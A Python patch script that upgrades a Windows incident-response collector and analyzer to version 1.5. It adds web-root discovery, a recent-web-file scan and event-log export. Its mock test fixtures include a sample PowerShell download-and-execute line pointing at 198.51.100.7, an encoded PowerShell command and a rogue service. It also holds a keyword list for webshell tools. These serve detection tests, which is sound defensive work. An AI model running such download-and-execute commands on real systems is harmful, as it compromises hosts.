# -*- coding: utf-8 -*-
"""v1.5 补丁：M14 Web 根/近期文件/自定义日志 + M15 EVTX 文本导出 + 分析器 evtx 解析 + 测试样本。"""
import io
import os

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)


def repl(txt, old, new, name):
    n = txt.count(old)
    assert n == 1, 'anchor %s count=%d' % (name, n)
    return txt.replace(old, new)


# =====================================================================
# 1. ir_collect.ps1
# =====================================================================
PS_FUNCS = r'''
# ============================================================
# M14 Web 根目录 / 近期文件 / 自定义日志路径发现（v1.5，PS2 兼容）
# ============================================================
function Get-WebBases([string]$server) {
    $r = New-Object System.Collections.ArrayList
    if ($server -eq 'nginx') {
        foreach ($line in ($script:ProcCsv -split "`r?`n")) {
            if ($line -match '(?i)nginx\.exe') {
                $parts = $line.Split(',')
                if ($parts.Length -ge 4 -and $parts[3] -ne '') {
                    $d = Split-Path -Parent $parts[3]
                    if (-not $r.Contains($d)) { [void]$r.Add($d) }
                }
            }
        }
        foreach ($p in @('C:\nginx', 'C:\nginx\nginx-1.19.2', 'D:\nginx', 'D:\nginx\nginx-1.19.2', 'D:\tools\nginx', 'C:\Program Files\nginx', 'C:\ProgramData\nginx')) {
            if ((Test-Path -LiteralPath $p) -and -not $r.Contains($p)) { [void]$r.Add($p) }
        }
    } elseif ($server -eq 'tomcat') {
        foreach ($line in ($script:ProcCsv -split "`r?`n")) {
            if ($line -match '(?i)catalina\.base') {
                if ($line -match '-Dcatalina\.base=("([^"]+)"|([^\s,\r\n]+))') {
                    $d = $Matches[2]; if (-not $d) { $d = $Matches[3] }
                    if ($d -ne '' -and -not $r.Contains($d)) { [void]$r.Add($d) }
                }
            }
        }
        foreach ($p in @('C:\tomcat', 'D:\tomcat', 'C:\apache-tomcat', 'D:\apache-tomcat')) {
            if (Test-Path -LiteralPath $p) {
                try {
                    foreach ($d in (Get-ChildItem -LiteralPath $p -Directory -Filter '*tomcat*' -ErrorAction SilentlyContinue)) {
                        if (-not $r.Contains($d.FullName)) { [void]$r.Add($d.FullName) }
                    }
                } catch {}
            }
        }
    } elseif ($server -eq 'apache') {
        foreach ($line in ($script:ProcCsv -split "`r?`n")) {
            if ($line -match '(?i)(httpd|apache2)\.exe') {
                $parts = $line.Split(',')
                if ($parts.Length -ge 4 -and $parts[3] -ne '') {
                    $d = Split-Path -Parent $parts[3]
                    if (-not $r.Contains($d)) { [void]$r.Add($d) }
                }
            }
        }
        foreach ($p in @('C:\Apache24', 'D:\Apache24', 'C:\xampp\apache', 'D:\xampp\apache', 'C:\phpstudy\Apache', 'D:\phpstudy\Apache', 'C:\Program Files\Apache Software Foundation\Apache2.2', 'C:\Program Files\Apache Software Foundation\Apache2.4')) {
            if ((Test-Path -LiteralPath $p) -and -not $r.Contains($p)) { [void]$r.Add($p) }
        }
    } elseif ($server -eq 'iis') {
        [void]$r.Add((Join-Path $env:SystemRoot 'System32\LogFiles'))
    }
    return $r
}

function Add-WebRootItem([string]$server, [string]$p, [string]$src) {
    if ($p -eq $null) { return }
    $p = $p.Trim()
    if ($p.Length -ge 2 -and $p.StartsWith('"') -and $p.EndsWith('"')) { $p = $p.Substring(1, $p.Length - 2) }
    if ($p.Length -ge 2 -and $p.StartsWith("'") -and $p.EndsWith("'")) { $p = $p.Substring(1, $p.Length - 2) }
    if ($p -eq '' -or $p -match '\$' -or $p -match '\*' -or $p -match '\?') { return }
    try { $p = [Environment]::ExpandEnvironmentVariables($p) } catch {}
    $p = $p -replace '/', '\'
    if ($p -notmatch '^[A-Za-z]:\\' -and $p -notmatch '^\\\\') { return }
    $p = $p.TrimEnd('\')
    if (-not (Test-Path -LiteralPath $p -PathType Container)) {
        if ($src -ne 'default') { [void]$script:WebPathsLog.Add('MISSING ' + $server + ' ' + $p + ' (' + $src + ')') }
        return
    }
    foreach ($x in $script:WebRootList) { if ($x.Path -ieq $p) { return } }
    [void]$script:WebRootList.Add(@{ Path = $p; Server = $server; Source = $src })
    [void]$script:WebPathsLog.Add('ROOT ' + $server + ' ' + $p + ' (' + $src + ')')
}

function Add-CustomWebLog([string]$server, [string]$raw, [string]$hint) {
    if ($raw -eq $null) { return }
    $raw = $raw.Trim()
    if ($raw.Length -ge 2 -and $raw.StartsWith('"') -and $raw.EndsWith('"')) { $raw = $raw.Substring(1, $raw.Length - 2) }
    if ($raw -eq '' -or $raw -match '\$' -or $raw -match '^(off|-|stderr|syslog:|memory:)' -or $raw -match '[*?|]') { return }
    $raw = $raw -replace '/', '\'
    if ($raw -notmatch '^[A-Za-z]:\\' -and $raw -notmatch '^\\\\') {
        $found = ''
        foreach ($b in (Get-WebBases $server)) {
            $cand = Join-Path $b $raw
            if (Test-Path -LiteralPath $cand) { $found = $cand; break }
        }
        if ($found -eq '') {
            [void]$script:WebPathsLog.Add('LOG_UNRESOLVED ' + $server + ' ' + $raw + ' (' + $hint + ')')
            return
        }
        $raw = $found
    }
    if (-not (Test-Path -LiteralPath $raw)) {
        [void]$script:WebPathsLog.Add('LOG_MISSING ' + $server + ' ' + $raw + ' (' + $hint + ')')
        return
    }
    [void]$script:WebPathsLog.Add('LOGPATH ' + $server + ' ' + $raw + ' (' + $hint + ')')
    $files = @()
    if (Test-Path -LiteralPath $raw -PathType Container) {
        try { $files = @(Get-ChildItem -LiteralPath $raw -ErrorAction SilentlyContinue) } catch {}
    } else {
        try { $files = @(Get-Item -LiteralPath $raw -ErrorAction SilentlyContinue) } catch {}
    }
    foreach ($f in $files) {
        if ($f.PSIsContainer) { continue }
        $nm = $f.Name
        $okName = $false
        if (($server -eq 'nginx' -or $server -eq 'apache') -and $nm -match '^(access|error)') { $okName = $true }
        if ($server -eq 'tomcat' -and $nm -match '^(localhost_access_log|localhost\.)') { $okName = $true }
        if ($server -eq 'iis' -and $nm -match '^u_ex') { $okName = $true }
        if (-not $okName) { continue }
        $destDir = Join-Path (Join-Path $script:Out $server) 'logs'
        Ensure-Dir $destDir
        $dest = Join-Path $destDir $nm
        if (Test-Path -LiteralPath $dest) { continue }
        Copy-LogFile $f.FullName $dest
        [void]$script:WebPathsLog.Add('COPIED_LOG ' + $server + ' ' + $f.FullName + ' -> ' + $server + '\logs\' + $nm)
    }
}

function Get-M14WebArtifacts {
    $script:WebRootList.Clear()
    $script:WebPathsLog.Clear()

    # 1) IIS applicationHost.config
    $iisConf = Join-Path $env:SystemRoot 'System32\inetsrv\config\applicationHost.config'
    if (Test-Path -LiteralPath $iisConf) {
        $itxt = Read-Lines $iisConf
        foreach ($m in [regex]::Matches($itxt, '(?i)physicalPath\s*=\s*"([^"]+)"')) {
            if ($m.Groups[1].Value -notmatch '(?i)\\inetsrv\\config\\') { Add-WebRootItem 'iis' $m.Groups[1].Value 'applicationHost.config' }
        }
        foreach ($m in [regex]::Matches($itxt, '(?i)logFile[^>]*directory\s*=\s*"([^"]+)"')) {
            Add-CustomWebLog 'iis' $m.Groups[1].Value 'applicationHost.config:logFile'
        }
    }

    # 2) 常见默认根
    $dIis = 'iis|' + (Join-Path $env:SystemRoot 'inetpub\wwwroot')
    $defs = @(
        $dIis, 'iis|D:\inetpub\wwwroot',
        'nginx|C:\nginx\html', 'nginx|D:\nginx\html', 'nginx|C:\nginx\www',
        'apache|C:\Apache24\htdocs', 'apache|D:\Apache24\htdocs', 'apache|C:\xampp\htdocs', 'apache|D:\xampp\htdocs',
        'apache|C:\phpstudy\WWW', 'apache|D:\phpstudy\WWW', 'apache|C:\phpStudy\PHPTutorial\WWW', 'apache|D:\phpStudy\PHPTutorial\WWW',
        'tomcat|C:\tomcat\webapps', 'tomcat|D:\tomcat\webapps', 'tomcat|C:\apache-tomcat\webapps', 'tomcat|D:\apache-tomcat\webapps',
        'generic|C:\wwwroot', 'generic|D:\wwwroot', 'generic|E:\wwwroot'
    )
    foreach ($d in $defs) {
        $parts = $d.Split('|')
        if ($parts.Length -ge 2) {
            $srv = $parts[0]; if ($srv -eq 'generic') { $srv = 'other' }
            Add-WebRootItem $srv $parts[1] 'default'
        }
    }

    # 3) nginx 配置（已采集副本）
    $nroot = Join-Path $script:Out 'nginx'
    if (Test-Path -LiteralPath $nroot) {
        $nconfs = @()
        try { $nconfs = @(Get-ChildItem -LiteralPath $nroot -Recurse -Filter '*.conf' -ErrorAction SilentlyContinue) } catch {}
        foreach ($c in $nconfs) {
            $txt = Read-Lines $c.FullName
            foreach ($m in [regex]::Matches($txt, '(?im)^\s*(?:root|alias)\s+([^;\r\n]+)\s*;')) {
                Add-WebRootItem 'nginx' $m.Groups[1].Value ('nginx:' + $c.Name)
            }
            foreach ($m in [regex]::Matches($txt, '(?im)^\s*(?:access_log|error_log)\s+(?:"([^"]+)"|([^\s;]+))')) {
                $v = $m.Groups[1].Value
                if ($v -eq '') { $v = $m.Groups[2].Value }
                Add-CustomWebLog 'nginx' $v ('nginx:' + $c.Name)
            }
        }
    }

    # 4) apache 配置
    $aconf = Join-Path $script:Out 'apache\conf\httpd.conf'
    if (Test-Path -LiteralPath $aconf) {
        $txt = Read-Lines $aconf
        foreach ($m in [regex]::Matches($txt, '(?im)^\s*DocumentRoot\s+(?:"([^"]+)"|([^\s#]+))')) {
            $v = $m.Groups[1].Value; if ($v -eq '') { $v = $m.Groups[2].Value }
            Add-WebRootItem 'apache' $v 'httpd.conf:DocumentRoot'
        }
        foreach ($m in [regex]::Matches($txt, '(?im)^\s*Alias\s+\S+\s+(?:"([^"]+)"|([^\s#]+))')) {
            $v = $m.Groups[1].Value; if ($v -eq '') { $v = $m.Groups[2].Value }
            Add-WebRootItem 'apache' $v 'httpd.conf:Alias'
        }
        foreach ($m in [regex]::Matches($txt, '(?im)^\s*(?:ErrorLog|CustomLog|TransferLog)\s+(?:"([^"]+)"|([^\s#]+))')) {
            $v = $m.Groups[1].Value; if ($v -eq '') { $v = $m.Groups[2].Value }
            Add-CustomWebLog 'apache' $v 'httpd.conf:log'
        }
    }

    # 5) tomcat
    foreach ($b in (Get-WebBases 'tomcat')) {
        Add-WebRootItem 'tomcat' (Join-Path $b 'webapps') 'tomcat:webapps'
        $sx = Join-Path $b 'conf\server.xml'
        if (Test-Path -LiteralPath $sx) {
            $txt = Read-Lines $sx
            foreach ($m in [regex]::Matches($txt, '(?i)appBase\s*=\s*"([^"]+)"')) {
                $v = $m.Groups[1].Value
                if ($v -notmatch '^[A-Za-z]:\\') { $v = Join-Path $b $v }
                Add-WebRootItem 'tomcat' $v 'server.xml:appBase'
            }
            foreach ($m in [regex]::Matches($txt, '(?i)docBase\s*=\s*"([^"]+)"')) {
                $v = $m.Groups[1].Value
                if ($v -notmatch '^[A-Za-z]:\\' -and $v -notmatch '^\\\\') { $v = Join-Path (Join-Path $b 'webapps') $v }
                Add-WebRootItem 'tomcat' $v 'server.xml:docBase'
            }
            foreach ($vm in [regex]::Matches($txt, '<Valve[^>]*AccessLogValve[^>]*>')) {
                if ($vm.Value -match '(?i)directory\s*=\s*"([^"]+)"') {
                    $dir = $Matches[1]
                    if ($dir -notmatch '^[A-Za-z]:\\') { $dir = Join-Path $b $dir }
                    Add-CustomWebLog 'tomcat' $dir 'server.xml:AccessLogValve'
                }
            }
        }
    }

    # 6) 扫描时间窗内近期 Web 文件
    $wEnd = Get-Date
    $wStart = $wEnd.AddDays(-7)
    if ($IncidentStart -ne '') { try { $t = [datetime]::Parse($IncidentStart); $wStart = $t } catch {} }
    if ($IncidentEnd -ne '') { try { $t = [datetime]::Parse($IncidentEnd); $wEnd = $t } catch {} }
    $extPat = '^\.(aspx|ashx|asmx|ascx|asp|php|php3|php4|php5|phtml|jsp|jspx|jspf|war|jar|config|htaccess|user\.ini|cgi|pl|py|sh|ps1|exe|dll|do|action|svc|cer|asa)$'
    $skipDir = @('node_modules', '.git', '.svn')
    $rows = New-Object System.Collections.ArrayList
    $scan = @{ Files = 0; Dirs = 0; Truncated = $false }
    $maxRows = 1000
    foreach ($root in $script:WebRootList) {
        $stack = New-Object System.Collections.ArrayList
        [void]$stack.Add(@{ D = $root.Path; Rel = ''; Depth = 0 })
        while ($stack.Count -gt 0 -and -not $scan.Truncated) {
            $cur = $stack[$stack.Count - 1]
            $stack.RemoveAt($stack.Count - 1)
            $scan.Dirs++
            $items = @()
            try { $items = @(Get-ChildItem -LiteralPath $cur.D -Force -ErrorAction SilentlyContinue) } catch {}
            foreach ($it in $items) {
                if ($scan.Files -ge 60000) { $scan.Truncated = $true; break }
                if ($it.PSIsContainer) {
                    if ($cur.Depth -lt 8 -and ($skipDir -notcontains $it.Name.ToLower())) {
                        $r2 = $it.Name
                        if ($cur.Rel -ne '') { $r2 = $cur.Rel + '\' + $it.Name }
                        [void]$stack.Add(@{ D = $it.FullName; Rel = $r2; Depth = ($cur.Depth + 1) })
                    }
                } else {
                    $scan.Files++
                    $ext = $it.Extension.ToLower()
                    $nm = $it.Name.ToLower()
                    $match = $false
                    if ($ext -match $extPat) { $match = $true }
                    if ($nm -eq 'web.config' -or $nm -eq '.htaccess' -or $nm -eq '.user.ini') { $match = $true }
                    if (-not $match) { continue }
                    if ($it.LastWriteTime -lt $wStart -or $it.LastWriteTime -gt $wEnd) { continue }
                    if ($rows.Count -ge $maxRows) { $scan.Truncated = $true; break }
                    $relp = $it.Name
                    if ($cur.Rel -ne '') { $relp = $cur.Rel + '\' + $it.Name }
                    $sha = ''
                    if ($it.Length -le 10485760) { $sha = (Get-Sha256 $it.FullName) }
                    $flag = ''
                    if ($nm -match '(shell|webshell|cmd|eval|hack|upfile|upload|chopper|behinder|godzilla)') { $flag = 'SUSPICIOUS_NAME' }
                    if ($nm -match '\.(jpg|jpeg|png|gif|txt|zip|rar|tmp)\.(aspx?|php\d?|jspx?|ashx|asmx)$') {
                        if ($flag -eq '') { $flag = 'DOUBLE_EXT' } else { $flag = $flag + ';DOUBLE_EXT' }
                    }
                    if ($flag -eq '') { $flag = 'RECENT' }
                    [void]$rows.Add(@{ Server = $root.Server; WebRoot = $root.Path; RelPath = $relp; Extension = $ext; Size = $it.Length; Mtime = $it.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss'); Sha256 = $sha; Flag = $flag })
                }
            }
        }
    }

    # 写 webroot_recent.csv
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine('Server,WebRoot,RelPath,Extension,Size,Mtime,Sha256,Flag')
    $sorted = @($rows | Sort-Object { $_.Mtime } -Descending)
    foreach ($r in $sorted) {
        [void]$sb.AppendLine(((Csv-Esc $r.Server) + ',' + (Csv-Esc $r.WebRoot) + ',' + (Csv-Esc $r.RelPath) + ',' + (Csv-Esc $r.Extension) + ',' + [string]$r.Size + ',' + (Csv-Esc $r.Mtime) + ',' + (Csv-Esc $r.Sha256) + ',' + (Csv-Esc $r.Flag)))
    }
    [System.IO.File]::WriteAllText((Join-Path $script:Out 'webroot_recent.csv'), $sb.ToString(), (New-Object System.Text.UTF8Encoding($true)))

    # 写 meta\web_paths.txt
    $wsb = New-Object System.Text.StringBuilder
    [void]$wsb.AppendLine('# M14 web roots / custom log paths  window=' + $wStart.ToString('yyyy-MM-dd HH:mm:ss') + ' ~ ' + $wEnd.ToString('yyyy-MM-dd HH:mm:ss'))
    foreach ($l in $script:WebPathsLog) { [void]$wsb.AppendLine($l) }
    [void]$wsb.AppendLine('RECENT_FILES total=' + $rows.Count + ' scanned_files=' + $scan.Files + ' scanned_dirs=' + $scan.Dirs + ' truncated=' + $scan.Truncated)
    [System.IO.File]::WriteAllText((Join-Path (Join-Path $script:Out 'meta') 'web_paths.txt'), $wsb.ToString(), (New-Object System.Text.UTF8Encoding($false)))
    if ($scan.Truncated) { [void]$script:Notes.Add('M14: webroot_recent.csv 达上限(1000 行)或扫描文件数超 60000，结果已截断') }
    if ($script:WebRootList.Count -eq 0) { return 'N/A' }
    return 'OK'
}

# ============================================================
# M15 EVTX 事件文本导出（按时间窗，供离线分析；v1.5）
# ============================================================
function Get-M15EvtxText {
    $dst = Join-Path $script:Out 'evtx_txt'
    Ensure-Dir $dst
    $enc = New-Object System.Text.UTF8Encoding($false)
    $uStart = ''; $uEnd = ''
    if ($IncidentStart -ne '') { try { $t = [datetime]::Parse($IncidentStart); $uStart = $t.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.fffZ') } catch {} }
    if ($IncidentEnd -ne '') { try { $t2 = [datetime]::Parse($IncidentEnd); $uEnd = $t2.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss.fffZ') } catch {} }
    $xpath = ''
    if ($uStart -ne '' -and $uEnd -ne '') { $xpath = "*[System[TimeCreated[@SystemTime>='" + $uStart + "' and @SystemTime<='" + $uEnd + "']]]" }
    elseif ($uStart -ne '') { $xpath = "*[System[TimeCreated[@SystemTime>='" + $uStart + "']]]" }
    elseif ($uEnd -ne '') { $xpath = "*[System[TimeCreated[@SystemTime<='" + $uEnd + "']]]" }
    $channels = @(
        'Security', 'System', 'Application',
        'Microsoft-Windows-PowerShell/Operational', 'Windows PowerShell',
        'Microsoft-Windows-TaskScheduler/Operational', 'Microsoft-Windows-WinRM/Operational',
        'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational',
        'Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational',
        'Microsoft-Windows-Windows Defender/Operational', 'Microsoft-Windows-Sysmon/Operational'
    )
    $winTxt = ($uStart + '~' + $uEnd)
    $rows = New-Object System.Collections.ArrayList
    [void]$rows.Add('Channel,File,Events,Cap,Window,Status,Note')
    foreach ($ch in $channels) {
        $safe = ($ch -replace '[^A-Za-z0-9]+', '_')
        $file = $safe + '.xml'
        $qargs = 'qe ' + (Q $ch) + ' /f:xml /c:20000 /rd:true'
        if ($xpath -ne '') { $qargs = 'qe ' + (Q $ch) + ' /q:' + (Q $xpath) + ' /f:xml /c:20000 /rd:true' }
        $r = Run-Exe 'wevtutil.exe' $qargs
        if ($r.Code -ne 0 -or $r.Out.Trim() -eq '') {
            $note = 'empty'
            if ($r.Code -ne 0) { $note = ('exit=' + $r.Code + ' ' + (($r.Err -replace '[\r\n]+', ' ').Trim()) -replace ',', ';') }
            if ($r.Code -eq 0) { [void]$rows.Add($ch + ',' + $file + ',0,20000,' + $winTxt + ',EMPTY,' + $note) }
            else { [void]$rows.Add($ch + ',' + $file + ',0,20000,' + $winTxt + ',FAIL,' + $note) }
            continue
        }
        $cnt = ([regex]::Matches($r.Out, '<Event[\s>]')).Count
        [System.IO.File]::WriteAllText((Join-Path $dst $file), $r.Out, $enc)
        $nnote = ''
        if ($cnt -ge 20000) { $nnote = 'cap reached, window may be incomplete' }
        [void]$rows.Add($ch + ',' + $file + ',' + $cnt + ',20000,' + $winTxt + ',OK,' + $nnote)
        try { [void](Run-Exe 'cmd.exe' '/c exit') } catch {}
    }
    [System.IO.File]::WriteAllText((Join-Path $script:Out 'evtx_txt_info.txt'), ($rows -join "`r`n"), $enc)
    return 'OK'
}

'''

p = os.path.join(ROOT, 'ir_collect.ps1')
txt = io.open(p, 'r', encoding='utf-8-sig').read()
txt = repl(txt, '# ir_collect.ps1  v1.4', '# ir_collect.ps1  v1.5', 'header')
txt = repl(txt, "$script:Version = '1.4'", "$script:Version = '1.5'", 'version')
txt = repl(txt, '$script:NginxLocations = New-Object System.Collections.ArrayList\n',
           '$script:NginxLocations = New-Object System.Collections.ArrayList\n'
           '$script:WebRootList = New-Object System.Collections.ArrayList\n'
           '$script:WebPathsLog = New-Object System.Collections.ArrayList\n', 'globals')
txt = repl(txt, 'function Get-M7Manifest {', PS_FUNCS + '\nfunction Get-M7Manifest {', 'insert funcs')
txt = repl(txt, "Run-Module 'M13' { Get-M13Domain }\n",
           "Run-Module 'M13' { Get-M13Domain }\n"
           "Run-Module 'M14' { Get-M14WebArtifacts }\n"
           "Run-Module 'M15' { Get-M15EvtxText }\n", 'module calls')
txt = repl(txt, "foreach ($d in @('meta', 'proc', 'evtx', 'nginx', 'tomcat', 'iis', 'apache', 'soc', 'persist', 'reg', 'db', 'files', 'shell', 'registry_hives', 'browser', 'samples', 'domain')) {",
           "foreach ($d in @('meta', 'proc', 'evtx', 'evtx_txt', 'nginx', 'tomcat', 'iis', 'apache', 'soc', 'persist', 'reg', 'db', 'files', 'shell', 'registry_hives', 'browser', 'samples', 'domain')) {", 'dirs')
old_m8 = "    [void]$sb.AppendLine('- 完整注册表 hive registry_hives\\；Defender persist\\defender.txt；BITS persist\\bits.txt；WLAN meta\\wlan.txt；浏览器历史/书签 browser\\；PS 转录 shell\\transcripts\\')\n"
new_m8 = old_m8 + ("    [void]$sb.AppendLine('### Web 取证与事件文本补充（M14/M15）')\n"
                   "    [void]$sb.AppendLine('- Web 根/自定义日志路径：meta\\web_paths.txt；近期 Web 文件：webroot_recent.csv')\n"
                   "    [void]$sb.AppendLine('- EVTX 事件文本（按时间窗）：evtx_txt\\；覆盖信息见 evtx_txt_info.txt')\n")
txt = repl(txt, old_m8, new_m8, 'm8 summary')
io.open(p, 'w', encoding='utf-8-sig', newline='').write(txt)
print('ir_collect.ps1 patched')

# =====================================================================
# 2. ir_analyze.py
# =====================================================================
p = os.path.join(ROOT, 'ir_analyze.py')
txt = io.open(p, 'r', encoding='utf-8').read()
anchor = "    print('analyzed: files=%d events=%d hits=%d out=%s' % (len(files), total, len(hits), outdir))\n"
assert txt.count(anchor) == 1
block = r'''    # ---------------- Windows 事件文本（evtx_txt）与 Web 近期文件
    web_extra = ''
    ev_extra = ''
    try:
        import ir_evtx
        wst, wmd = ir_evtx.run_web_report(root, outdir)
        if wmd:
            with io.open(os.path.join(outdir, 'analysis.md'), 'a', encoding='utf-8') as f:
                f.write('\n## Web 根目录与近期文件（M14）\n' + '\n'.join(wmd) + '\n')
            web_extra = 'web: roots=%d recent=%d flagged=%d' % (
                wst.get('web_roots', 0), wst.get('web_recent_rows', 0), wst.get('web_flagged', 0))
    except Exception as e:
        web_extra = 'web-fail: ' + str(e)[:200]
    try:
        import ir_evtx
        evr = ir_evtx.run_evtx(root, outdir, win_start, win_end, iocs, iocs_low, fmt_ts)
        emd = evr.get('md') or []
        if emd:
            with io.open(os.path.join(outdir, 'analysis.md'), 'a', encoding='utf-8') as f:
                f.write('\n## Windows 事件日志解析（evtx_txt）\n' + '\n'.join(emd) + '\n')
        ev_extra = 'evtx: events=%d suspicious=%d ioc_hits=%d' % (
            evr.get('in_window', 0), evr.get('suspicious', 0), evr.get('ioc_hits', 0))
    except Exception as e:
        ev_extra = 'evtx-fail: ' + str(e)[:200]

'''
txt = txt.replace(anchor, block + anchor)
old_print = "    if parse_extra:\n        print(parse_extra.strip())\n"
new_print = ("    if parse_extra:\n        print(parse_extra.strip())\n"
             "    if web_extra:\n        print(web_extra)\n"
             "    if ev_extra:\n        print(ev_extra)\n")
assert txt.count(old_print) == 1
txt = txt.replace(old_print, new_print)
io.open(p, 'w', encoding='utf-8', newline='').write(txt)
print('ir_analyze.py patched')

# =====================================================================
# 3. tests/make_mock.py
# =====================================================================
p = os.path.join(HERE, 'make_mock.py')
txt = io.open(p, 'r', encoding='utf-8').read()
anchor = "    w(os.path.join(root, 'meta', 'ioc.txt'), '192.0.2.2\\nevil-scan\\nEvil-Agent\\n')\n    return root\n"
assert txt.count(anchor) == 1
new_mock = r'''    w(os.path.join(root, 'meta', 'ioc.txt'), '192.0.2.2\nevil-scan\nEvil-Agent\n203.0.113.9\n198.51.100.7\n')
    # ---- evtx_txt（M15 导出的事件 XML）与 webroot_recent.csv（M14）
    ns = "http://schemas.microsoft.com/win/2004/08/events/event"
    def ev_xml(prov, eid, utc, chan, datas):
        ds = ''.join("<Data Name='%s'>%s</Data>" % (k, v) for k, v in datas)
        return ("<Event xmlns='%s'><System><Provider Name='%s'/><EventID>%s</EventID><Level>0</Level>"
                "<TimeCreated SystemTime='%s'/><EventRecordID>1</EventRecordID><Channel>%s</Channel>"
                "<Computer>FS01</Computer><Security UserID='S-1-5-18'/></System>"
                "<EventData>%s</EventData></Event>" % (ns, prov, eid, utc, chan, ds))
    sec = [
        ev_xml('Microsoft-Windows-Security-Auditing', '4624', '2026-11-26T02:00:00.000Z', 'Security',
               [('TargetUserName', 'Administrator'), ('LogonType', '10'), ('IpAddress', '203.0.113.9'), ('WorkstationName', 'ATTACK')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '4625', '2026-11-26T03:00:00.000Z', 'Security',
               [('TargetUserName', 'admin'), ('LogonType', '3'), ('IpAddress', '203.0.113.10'), ('SubStatus', '0xc000006d')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '4688', '2026-11-26T04:00:00.000Z', 'Security',
               [('SubjectUserName', 'alice'), ('NewProcessName', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'),
                ('CommandLine', 'powershell.exe -NoProfile -enc SQBFAFgA -Command Invoke-Expression'), ('ParentProcessName', 'C:\\Windows\\System32\\cmd.exe')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '1102', '2026-11-26T05:00:00.000Z', 'Security',
               [('SubjectUserName', 'alice')]),
        ev_xml('Microsoft-Windows-Security-Auditing', '4624', '2026-11-29T02:00:00.000Z', 'Security',
               [('TargetUserName', 'late-user'), ('LogonType', '3'), ('IpAddress', '203.0.113.99')]),
    ]
    sysx = [
        ev_xml('Service Control Manager', '7045', '2026-11-26T06:00:00.000Z', 'System',
               [('ServiceName', 'EvilSvc'), ('ImagePath', 'C:\\Users\\Public\\svc.exe'), ('ServiceType', 'user mode service'), ('StartType', 'auto start'), ('AccountName', 'LocalSystem')]),
    ]
    psx = [
        ev_xml('Microsoft-Windows-PowerShell', '4104', '2026-11-26T07:00:00.000Z', 'Microsoft-Windows-PowerShell/Operational',
               [('MessageNumber', '1'), ('MessageTotal', '1'), ('ScriptBlockText', 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a.ps1")'), ('Path', '')]),
        ev_xml('Microsoft-Windows-PowerShell', '4104', '2026-11-25T07:00:00.000Z', 'Microsoft-Windows-PowerShell/Operational',
               [('MessageNumber', '1'), ('MessageTotal', '1'), ('ScriptBlockText', 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/out-of-window.ps1")'), ('Path', '')]),
    ]
    w(os.path.join(root, 'evtx_txt', 'Security.xml'), '\n'.join(sec) + '\n')
    w(os.path.join(root, 'evtx_txt', 'System.xml'), '\n'.join(sysx) + '\n')
    w(os.path.join(root, 'evtx_txt', 'Microsoft_Windows_PowerShell_Operational.xml'), '\n'.join(psx) + '\n')
    w(os.path.join(root, 'evtx_txt_info.txt'), 'Channel,File,Events,Cap,Window,Status,Note\n'
      'Security,Security.xml,5,20000,...,OK,\nSystem,System.xml,1,20000,...,OK,\n')
    w(os.path.join(root, 'webroot_recent.csv'), '\n'.join([
        'Server,WebRoot,RelPath,Extension,Size,Mtime,Sha256,Flag',
        'iis,C:\\inetpub\\wwwroot,uploads/shell.aspx,.aspx,1234,2026-11-26 10:00:00,abc123,SUSPICIOUS_NAME',
        'iis,C:\\inetpub\\wwwroot,index.html,.html,100,2026-10-01 10:00:00,,',
    ]) + '\n', 'utf-8-sig')
    w(os.path.join(root, 'meta', 'web_paths.txt'), 'ROOT iis C:\\inetpub\\wwwroot (applicationHost.config)\n'
      'COPIED_LOG nginx D:\\weblog\\access.log -> nginx\\logs\\access.log\n')
    return root
'''
txt = txt.replace(anchor, new_mock)
io.open(p, 'w', encoding='utf-8', newline='').write(txt)
print('make_mock.py patched')

# =====================================================================
# 4. tests/test_analyze.py
# =====================================================================
p = os.path.join(HERE, 'test_analyze.py')
txt = io.open(p, 'r', encoding='utf-8').read()
anchor = "    print('TEST_ANALYZE OK: rows=%d hits=%d' % (len(rows), len(hits)))\n"
assert txt.count(anchor) == 1
add = r'''    # ---- v1.5: evtx_txt 解析 + webroot_recent
    et = read_csv(os.path.join(out, 'evtx_timeline.csv'))
    assert len(et) == 6, 'evtx_timeline rows=%d (expected 6)' % len(et)
    assert any(x['event_id'] == '4624' and x['src_ip'] == '203.0.113.9' and x['logon_type'] == '10' for x in et), et
    assert not any(x['src_ip'] == '203.0.113.99' for x in et), 'out-of-window evtx leaked'
    es = read_csv(os.path.join(out, 'evtx_suspicious.csv'))
    eids = set(x['event_id'] for x in es)
    assert '4688' in eids and '4104' in eids and '7045' in eids and '1102' in eids, eids
    eh = read_csv(os.path.join(out, 'evtx_hits.csv'))
    assert any(h['ioc'] == '203.0.113.9' for h in eh), eh
    assert any(h['ioc'] == '198.51.100.7' for h in eh), eh
    assert 'Windows 事件日志解析' in md and '7045' in md and '203.0.113.9' in md, 'analysis.md 缺少 evtx 小节'
    assert 'Web 根目录与近期文件' in md and 'shell.aspx' in md, 'analysis.md 缺少 web 小节'
    assert 'evtx: events=6' in r.stdout.decode('utf-8', 'replace'), r.stdout
'''
txt = txt.replace(anchor, add + anchor)
io.open(p, 'w', encoding='utf-8', newline='').write(txt)
print('test_analyze.py patched')
